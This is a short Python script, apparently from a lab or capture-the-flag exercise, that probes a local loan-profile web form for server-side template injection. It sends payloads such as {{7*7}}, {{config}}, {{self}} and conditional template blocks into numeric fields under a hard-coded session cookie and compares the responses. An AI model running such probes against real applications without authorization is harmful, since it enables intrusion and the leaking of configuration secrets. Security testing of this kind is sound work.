import requests

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "name": "John",
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit(field, value):
    data = BASE_DATA.copy()
    data[field] = value
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code, len(r.text)
    except Exception as e:
        return None, str(e)

print("[*] Verifying numeric field SSTI channel...")
field = "loan_amount"
tests = [
    ("baseline_valid", "10000.0"),
    ("baseline_int", "10000"),
    ("ssti_calc", "{{7*7}}"),
    ("ssti_safe_str", "{{'hello'}}"),
    ("if_false_safe", "{% if 1==2 %}SAFE{% endif %}"),
    ("if_true_safe", "{% if 1==1 %}SAFE{% endif %}"),
    ("plain_string", "abc"),
    ("empty", ""),
    ("zero", "0"),
    ("negative", "-100"),
    ("ssti_config", "{{config}}"),
    ("ssti_self", "{{self}}"),
]

for name, val in tests:
    status, length = submit(field, val)
    print(f"  {name:<20} loan_amount={val:<30} -> {status} len={length}")

# Also test loan_term_months and monthly_payment with key payloads
print("\n[*] Cross-field comparison...")
for f in ["loan_term_months", "monthly_payment"]:
    for name, val in [("baseline", "60" if f=="loan_term_months" else "212.47"), ("ssti", "{{7*7}}"), ("if_false", "{% if 1==2 %}X{% endif %}")]:
        status, length = submit(f, val)
        print(f"  {f:<20} {name:<10} -> {status} len={length}")

print("\n[*] Done.")
